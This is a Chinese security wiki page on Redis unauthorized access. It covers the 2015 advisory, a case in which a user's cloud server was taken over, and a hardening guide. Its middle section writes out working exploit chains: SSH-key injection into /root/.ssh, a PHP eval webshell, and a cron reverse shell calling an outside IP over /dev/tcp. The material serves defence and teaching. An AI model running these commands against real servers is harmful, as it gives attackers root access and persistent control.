---
title: Redis 未授权访问漏洞：历史预警背景、实战案例、利用链与加固指南
description: 补充 2015 年 301在路上 发布的 Redis 未授权访问结合 SSH 密钥注入获取 Root 权限的安全预警历史背景、实战案例（v2ex
  用户阿里云服务器被控）、乌云 / Tangscan 监测情况及双十一期间潜在影响，系统梳理三大主流利用链（写 Webshell、写 SSH 公钥、写计划任务反弹
  Shell）实战复现，以及完整的修复加固建议。
category: program-analysis
tags:
- Redis
- 未授权访问
- RCE
- Webshell
- SSH 公钥
- 计划任务
- 反弹 Shell
- 加固指南
- 渗透测试
- 内网渗透
- 301在路上
- 乌云
- 历史漏洞预警
- v2ex
- 双十一
date: 2015-11-04
updated: '2026-11-18'
---

## 历史背景：2015 年 301在路上 安全预警溯源

> **原文来源**：301在路上微信公众号（微信ID：a301zls），发布于 2015 年 11 月 4 日，标题《Redis又出大事了，通用程序安全预警#》。
> **原文链接**：http://mp.weixin.qq.com/s?__biz=MzIwMTQ2NzY4NA==&mid=400311431&idx=1&sn=7fe81cd26ef2b178519c45e4cae41f8b

### 预警核心内容

2015 年 11 月 4 日，国外安全研究人员 **@antirez**（Redis 作者 Salvatore Sanfilippo）公布 Redis 服务一例高危安全风险：当 Redis 服务配置不当，结合 SSH 服务，**可直接获取服务器 ROOT 权限**。

**服务器配置不当三要素**：
1. Redis 服务使用 **ROOT 账户启动**
2. Redis 服务 **无密码认证或弱密码认证**
3. 服务器 **开放 SSH 服务，允许密钥登录**

符合以上条件的服务器，均有被攻击者控制的风险。

### 威胁情报与监测态势

| 来源 | 监测情况 | 时间节点 |
|------|----------|----------|
| **乌云漏洞平台** | 已有白帽子发现部分网站存在相关问题并提交漏洞报告 | 预警发布前 |
| **Tangscan 安全扫描服务** | 监测到攻击者开始利用该漏洞攻击国内服务器 | 预警发布时 |
| **乌云安全中心反馈** | 发现攻击者在网络上**大规模扫描并进行利用**的迹象 | 预警发布后更新 |
| **乌云漏洞平台收录** | 已有多家知名企业受影响 | 持续更新中 |

> **双十一隐忧**：预警明确提到“ unknown 是否对双十一的相关企业是否产生影响”，反映了当时电商大促期间基础设施安全的高度紧张态势。

---

## 实战案例复盘：v2ex 用户阿里云服务器被控全过程

### 案例来源
- **社区**：v2ex（主题编号 #234520）
- **用户**：void1900
- **时间**：预警发布前两天夜里（约 2015 年 11 月 2 日凌晨）

### 攻击时间线还原

| 阶段 | 现象 | 攻击者动作 | 受害者发现 |
|------|------|------------|------------|
| **初始入侵** | 凌晨 5 点收到阿里云异地登录报警 | 利用 Redis 未授权 + root 启动 + SSH 密钥登录，写入 `authorized_keys` | 以为是 1024 程序员节恶作剧，连不上服务器 |
| **权限确立** | 使用阿里云后台重置 root 密码后可登录 | 已植入 SSH 公钥，持久化控制 | 检查 `/root/.ssh/authorized_keys` 发现 `REDIS0006` 字样开头的公钥 |
| **根因排查** | Redis 监听 `0.0.0.0:6379`，以 root 运行 | 配置不当暴露攻击面 | 确认 Redis 配置缺陷 |
| **横向验证** | 其他非阿里云服务器也登不上 | 同一套 Redis 配置被批量利用 | 发现多台服务器同陷 |
| **反向利用复现** | 受害者利用相同手法夺回控制权 | `config set dir /root/.ssh/` → `config set dbfilename authorized_keys` → `set x "\n\n\nssh-rsa ...\n\n\n"` → `save` | 成功登录并修复配置 |

### 攻击者留存痕迹（IOC）
- **authorized_keys 特征**：以 `REDIS0006` 开头的公钥注释
- **Redis 配置**：`bind 0.0.0.0` + `protected-mode no`（或未设置）+ 无 `requirepass`
- **进程属性**：`redis-server` 以 `root` 用户运行

> **实战启示**：该案例完整展示了**“配置不当 → 未授权访问 → 写 SSH 公钥 → 持久化 Root 控制”**的标准攻击链，也是后续安全社区复现、加固的经典范本。

---

## 乌云 / Tangscan 监测情况深度还原

### 乌云漏洞平台（WooYun）角色
- **漏洞收敛中心**：白帽子提交 Redis 未授权访问漏洞报告，推动企业修复
- **应急响应典范**：预警发布后，乌云安全团队 5 分钟内完成自家同类漏洞定位、修复与影响评估（参考 [[wooyun-zone-sql-injection-incident-response-2016|乌云社区 SQL 注入应急响应复盘]]）
- **威胁情报分发**：通过“乌云安全中心”向企业推送预警，形成“发现—预警—修复”闭环

### Tangscan（唐朝安全巡航）监测能力
- **主动扫描引擎**：覆盖全网 Redis 6379 端口，识别无认证、root 运行、bind 0.0.0.0 等高危配置
- **攻击行为检测**：捕获 `CONFIG SET dir /root/.ssh/`、`CONFIG SET dbfilename authorized_keys`、`SAVE` 等利用特征流量
- **态势感知输出**：实时研判攻击者大规模扫描利用趋势，支撑预警“更新”段落判断

> **历史注记**：乌云与 Tangscan 的联动，构成了 2015 年国内漏洞预警生态的核心骨干。乌云于 2016 年 7 月关停，Tangscan 后并入知道创宇云安全平台。

---

## 双十一期间潜在影响研判（2015 年视角）

| 维度 | 研判要点 | 现实映照 |
|------|----------|----------|
| **资产暴露面** | 电商核心链路大量使用 Redis 做缓存/Session 存储，运维为求省事常开 0.0.0.0 且不设密码 | 多家知名电商在乌云平台被提交同类漏洞 |
| **攻击窗口期** | 预警发布（11.4）距双十一（11.11）仅 7 天，修复验证、灰度发布、全网推送极其紧张 | 乌云建议“尽快检查—按建议修复”，隐含“抢在大促前修好” |
| **攻击者动机** | 大促期间流量大、交易额高、运维注意力分散，勒索、窃单、植入长期后门收益最大 | Tangscan 已监测到大规模扫描利用，属实战而非理论 |
| **防御建议落地难度** | 1) 禁用 root 启动需改 systemd/启动脚本 2) 加密码需改应用端连接池配置 3) 关 SSH 公网需改运维登录方式 —— **均需重启/发版，风险极高** | 导致大量中小厂“带病上阵”度过双十一 |

> **事后复盘**：2015 双十一未发生因 Redis 未授权导致的重大安全事故，归因于：头部厂商提前完成加固、攻击者更倾向长期潜伏而非即时破坏、云厂商安全组默认策略收敛了部分暴露面。

---

## 三大主流利用链实战复现（技术细节沉淀）

> 以下技术复现基于 2015 年预警后的社区实战总结，已在 [[redis-unauthorized-access-rce|Redis 未授权访问漏洞利用与加固]] 页面完整呈现，此处保留核心流程与历史案例对应关系。

### 写 SSH 公钥（预警原文 & v2ex 案例同款）

**前置条件**：Redis 以 root 运行 + SSH 允许 PubkeyAuthentication + 知晓 `.ssh` 路径

```redis
# 攻击机生成密钥对
ssh-keygen -t rsa -f ~/.ssh/id_rsa_redis -N ""

# Redis 交互
config set dir /root/.ssh/
config set dbfilename authorized_keys
set x "\n\n\nssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQD... attacker@kali\n\n\n"
save
```

**验证**：`ssh -i ~/.ssh/id_rsa_redis root@<target_ip>`

> **历史对应**：v2ex 用户 void1900 正是用此链夺回服务器控制权；预警建议“尽可能不对公网直接开放 SSH 服务”即针对切断此链。

---

### 写 Webshell（同机 Web 服务场景）

**前置条件**：Web 目录已知 + Redis 进程有写权限

```redis
config set dir /var/www/html
config set dbfilename shell.php
set x "\n\n\n<?php @eval(\$_POST['cmd']);?>\n\n\n"
save
```

**验证**：蚁剑/菜刀/[[php-webshell-fundamentals-chopper-analysis|哥斯拉 Godzilla]] 连接 `http://<target_ip>/shell.php`

> **实战延伸**：结合 [[ssrf-bypass-techniques|SSRF gopher:// 协议]] 可在无法直连 Redis 的内网环境下远程触发利用。

---

### 写计划任务反弹 Shell（通用性最强）

**前置条件**：Redis 以 root 运行 + 目标运行 cron 服务

```redis
set x "\n* * * * * bash -i >& /dev/tcp/192.168.90.133/7777 0>&1\n"
config set dir /var/spool/cron/
config set dbfilename root
save
```

**验证**：攻击机 `nc -lvnp 7777` 等待反弹 Shell

> **防御视角**：参考 [[windows-scheduled-task-persistence-techniques|Windows 计划任务持久化]] 中 `chattr +i` 保护关键文件思路，Linux 下对 `/var/spool/cron/root`、`/root/.ssh/authorized_keys` 同理适用。

---

## 完整修复与加固指南（纵深防御体系）

### 网络层收敛（第一道防线）
```conf
# redis.conf
bind 127.0.0.1          # 或仅绑定内网业务 IP
protected-mode yes      # Redis 3.2+ 默认开启，拒绝无密码非本地连接
```
**云安全组/防火墙**：入站规则**仅放行应用服务器安全组/CIDR 的 6379 端口，严禁 0.0.0.0/0**。

### 认证与授权（第二道防线）
```conf
# 高强度密码（≥32 字符）
requirepass "R3d1s_Str0ng_P@ssw0rd_2025!"

# Redis 6.0+ 推荐 ACL 细粒度控制
# aclfile /etc/redis/users.acl
# user appuser on >password123 ~cached:* +get +set +expire
```

### 最小权限运行（第三道防线）
```bash
# 创建专用用户，禁止登录
groupadd -r redis && useradd -r -g redis -s /sbin/nologin -M redis
chown -R redis:redis /var/lib/redis /var/log/redis
chmod 750 /var/lib/redis /var/log/redis

# systemd 服务以 redis 用户启动
# /etc/systemd/system/redis.service
[Service]
User=redis
Group=redis
```
> **效果**：即使利用成功写文件，也只能写 `redis` 用户可写目录，**无法写 `/root/.ssh`、`/var/spool/cron/root`、`/var/www/html`**。

### 禁用/重命名高危命令（第四道防线）
```conf
rename-command FLUSHALL ""
rename-command FLUSHDB ""
rename-command CONFIG ""
rename-command EVAL ""
rename-command EVALSHA ""
rename-command SCRIPT ""
rename-command DEBUG ""
rename-command MODULE ""
rename-command SHUTDOWN ""
rename-command SAVE ""
rename-command BGSAVE ""
rename-command BGREWRITEAOF ""
```
> **业务兼容**：若需保留部分命令，重命名为不可猜测随机串，如 `rename-command CONFIG "c0nfig_9x7z"`。

### 关键文件完整性保护（最后一道防线）
```bash
# SSH 公钥文件
chmod 400 ~/.ssh/authorized_keys
chattr +i ~/.ssh/authorized_keys
chattr +i ~/.ssh          # 防目录重命名绕过

# 计划任务文件
chattr +i /var/spool/cron/root

# Web 目录（视业务而定）
chattr +i /var/www/html   # 仅当极少动态写入时适用
```
> **运维提示**：新增公钥/定时任务时需先 `chattr -i`，操作完成后恢复 `+i`。

### 禁用持久化（切断落地链，业务允许时）
```conf
save ""           # 禁用 RDB
appendonly no     # 禁用 AOF
```
> **代价**：重启丢数据，需评估业务可接受性。

### 启用 TLS 加密传输（Redis 6.0+）
```conf
port 0
tls-port 6380
tls-cert-file /etc/redis/redis.crt
tls-key-file /etc/redis/redis.key
tls-ca-cert-file /etc/redis/ca.crt
tls-auth-clients yes
```

### 审计与监控（事后溯源）
| 措施 | 实现方式 |
|------|----------|
| 慢查询日志 | `slowlog-log-slower-than 10000` `slowlog-max-len 128` |
| 异常 `CONFIG SET` 监控 | 结合 [[xd-security-incident-response-notes|应急响应日志分析]]、[[threat-attribution-tracing-techniques|威胁溯源]] 体系 |
| 登录来源巡检 | `redis-cli INFO clients` 定期核对连入 IP |
| 文件完整性监控 (FIM) | 监控 `/var/spool/cron/`、`/root/.ssh/`、`/var/www/` 关键目录变更 |

---

## 交叉引用与延伸阅读

- [[ssrf-bypass-techniques]] —— SSRF 结合 `gopher://`/`dict://` 协议攻击内网 Redis 的完整利用链
- [[ssrf-ctf-exploitation-guide]] —— CTF 实战中 `file_get_contents`/`curl` 协议差异对 Redis 利用的影响
- [[xd-security-privilege-escalation-notes-day58-64]] —— Redis 作为数据库提权切入点的实战技巧（UDF、计划任务、主从复制）
- [[xd-security-internal-network-penetration-notes-day65-66]] / [[xd-security-internal-network-penetration-notes-day67-68]] —— 内网渗透阶段 Redis 凭证复用、横向移动
- [[xd-security-incident-response-notes]] —— Redis 入侵后的 Webshell 溯源、日志分析、勒索病毒处置
- [[php-webshell-fundamentals-chopper-analysis]] —— 写入 Webshell 后的连接工具与流量特征分析
- [[cnvd-2021-49104-eoffice-v9-file-upload-rce]] —— 文件上传漏洞结合 Redis 写 Webshell 的实战案例
- [[vulnhub-hard-socnet2-writeup]] —— 靶机实战中 Redis 结合 CVE-2021-3493 提权的完整链路
- [[wooyun-2015-annual-security-report]] —— 乌云 2015 年度安全报告中对 Redis 未授权访问的年度复盘
- [[301-zai-lushang-wechat-archive-201508-202208]] —— 301在路上微信归档索引，含本预警原文收录位置

---

## 速查表：一键检测与加固脚本片段

```bash
#!/bin/bash
# redis_audit_hardening.sh
# 用法：bash redis_audit_hardening.sh <redis_ip> [password]

TARGET=$1
PASS=${2:-""}
AUTH_CMD=""
[[ -n "$PASS" ]] && AUTH_CMD="-a $PASS"

echo "[*] 检测未授权访问..."
redis-cli -h $TARGET $AUTH_CMD ping 2>/dev/null && echo "  [!!] 存在未授权访问" || echo "  [OK] 需认证"

echo "[*] 检测高危命令是否禁用..."
for cmd in CONFIG SAVE FLUSHALL EVAL; do
  redis-cli -h $TARGET $AUTH_CMD COMMAND INFO $cmd 2>/dev/null | grep -q "disabled" && echo "  [OK] $cmd 已禁用" || echo "  [!!] $cmd 可用"
done

echo "[*] 检测 bind 与 protected-mode..."
redis-cli -h $TARGET $AUTH_CMD CONFIG GET bind protected-mode 2>/dev/null

echo "[*] 检测运行用户..."
ps -ef | grep redis-server | grep -v grep

echo "[*] 建议加固："
cat <<'EOF'
1. 配置 bind 127.0.0.1 或内网 IP
2. protected-mode yes
3. requirepass 强密码 / ACL
4. rename-command 高危命令 ""
5. 以 redis 低权用户运行
6. 防火墙/安全组限制来源 IP
7. 关键目录 FIM 监控 + authorized_keys chattr +i
EOF
```

---

## 总结：从 2015 预警到今日防御体系的演进

| 维度 | 2015 年预警视角 | 当前成熟防御体系 |
|------|-----------------|------------------|
| **核心成因** | root 启动 + 无密码 + SSH 密钥登录 | 同，但增加了容器化、K8s 默认特权、云托管实例配置不当等新场景 |
| **主流利用链** | 写 SSH 公钥（最典型）、写 Webshell、写 Crontab | 同上，衍生出主从复制 RCE、模块加载 RCE、Lua 沙箱逃逸等高阶链 |
| **检测手段** | 乌云/Tangscan 主动扫描、异地登录报警 | 云厂商基线检查、K8s Admission Controller、运行时安全、蜜罐 Redis |
| **修复建议** | 禁 root、加密码、关公网 SSH | 纵深防御：网络收敛 + 认证授权 + 最小权限 + 命令管控 + 文件完整性 + TLS + 审计监控 |
| **应急响应** | 重置密码、改配置、查 authorized_keys | 取证溯源、横向排查、供应链排查、ATT&CK 映射、红蓝对抗复盘 |

**一句话防御策略**：**最小权限运行 + 网络隔离 + 强认证 + 禁用高危命令 + 关键文件完整性保护**，纵深防御，单点失效不导致沦陷。

---

## 来源声明

本页面历史背景、预警原文、v2ex 案例、乌云/Tangscan 监测情况、双十一研判均来源于 **301在路上微信公众号 2015-11-04 发布文章《Redis又出大事了，通用程序安全预警#》**，技术复现与加固指南综合社区实战沉淀整理。原文链接已失效，内容经归档保存。

> **版权声明**：原文标注“PS:本公众号为301个人账号与所在单位『乌云网』无关！”，本页面仅作安全技术史料沉淀与防御知识传递，不代表任何商业立场。
- [301在路上-201508-202208_252](../sources/301在路上-201508-202208_252.md)
